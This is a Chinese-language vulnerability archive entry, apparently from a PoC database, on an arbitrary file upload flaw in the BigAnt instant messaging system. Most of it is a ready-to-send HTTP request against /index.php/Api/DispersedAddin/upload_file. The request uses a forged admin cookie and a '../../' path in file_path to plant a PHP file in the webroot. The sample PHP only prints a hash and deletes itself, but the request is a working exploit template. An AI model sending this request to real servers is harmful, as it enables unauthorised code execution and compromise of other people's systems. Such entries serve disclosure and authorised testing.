---
title: 九麒科技 BigAnt 即时通讯系统 upload_file 任意文件上传漏洞
cve: ''
severity: 高危
type: 任意上传
vendor: ''
product: 即时通讯系统
published: '2026-02-06'
poc: Public
language: http
source: https://vip.vulbox.com/detail/2019677847450423296
biupoc_url: https://poc.biu.life/ti/lPZEbM9LwH3i58ufVJBf0qxFz80D4LMCq4Mlbo0nCuPEftSIlXC4CoKRai2NEGT8qOT2R8KhXknsjDEuVUaC6kp_RXE73z32knS0nfF9X5LO2RmM2fHexl_JkLcW6I1WwQK0ixDn
references:
- https://mrxn.net/jswz/bigant-upload_file-rce.html
- https://cn-sec.com/archives/5018132.html
- https://www.secevery.com/toBugInfo?id=1866391129580945410
- https://cn-sec.com/archives/4983996.html
- https://cn-sec.com/archives/4985836.html
- https://mrxn.net/jswz/bigant-dispersedOrg-upload_file-rce.html
- https://www.bigant.cn/article/news.html
- https://cn-sec.com/archives/3922830.html
- http://wiki.tidesec.com/docs/Weapon/Weapon-1h6148i90h7sj
---

# 九麒科技 BigAnt 即时通讯系统 upload_file 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lPZEbM9LwH3i58ufVJBf0qxFz80D4LMCq4Mlbo0nCuPEftSIlXC4CoKRai2NEGT8qOT2R8KhXknsjDEuVUaC6kp_RXE73z32knS0nfF9X5LO2RmM2fHexl_JkLcW6I1WwQK0ixDn) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意上传
- **影响产品**：即时通讯系统
- **收录日期**：2026-02-06
- **PoC 状态**：Public

## 描述

九麒科技 BigAnt 即时通讯系统 upload_file 任意文件上传漏洞

## PoC

```http
POST /index.php/Api/DispersedAddin/upload_file HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=abcdefgh
Content-Length: 303
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv136.0) Gecko/20100101 Firefox/136.0
Cookie: account=admin
Accept-Encoding: gzip
Connection: close

--abcdefgh
Content-Disposition: form-data; name="file"; filename="file"

<?php echo md5("DHtGdgEA");unlink(__FILE__);?>
--abcdefgh
Content-Disposition: form-data; name="file_info";

[{"file_path": "../../im_webserver/www/eCBCA1c7.php", "file_name": "test.txt", "file_size": "1024"}]
--abcdefgh--
```

独立文件：[`pocs/2026/2026_九麒科技-bigant-即时通讯系统-upload-file-任意文件上传漏洞.http`](../../pocs/2026/2026_九麒科技-bigant-即时通讯系统-upload-file-任意文件上传漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/2019677847450423296
- https://mrxn.net/jswz/bigant-upload_file-rce.html
- https://cn-sec.com/archives/5018132.html
- https://www.secevery.com/toBugInfo?id=1866391129580945410
- https://cn-sec.com/archives/4983996.html
- https://cn-sec.com/archives/4985836.html
- https://mrxn.net/jswz/bigant-dispersedOrg-upload_file-rce.html
- https://www.bigant.cn/article/news.html
- https://cn-sec.com/archives/3922830.html
- http://wiki.tidesec.com/docs/Weapon/Weapon-1h6148i90h7sj
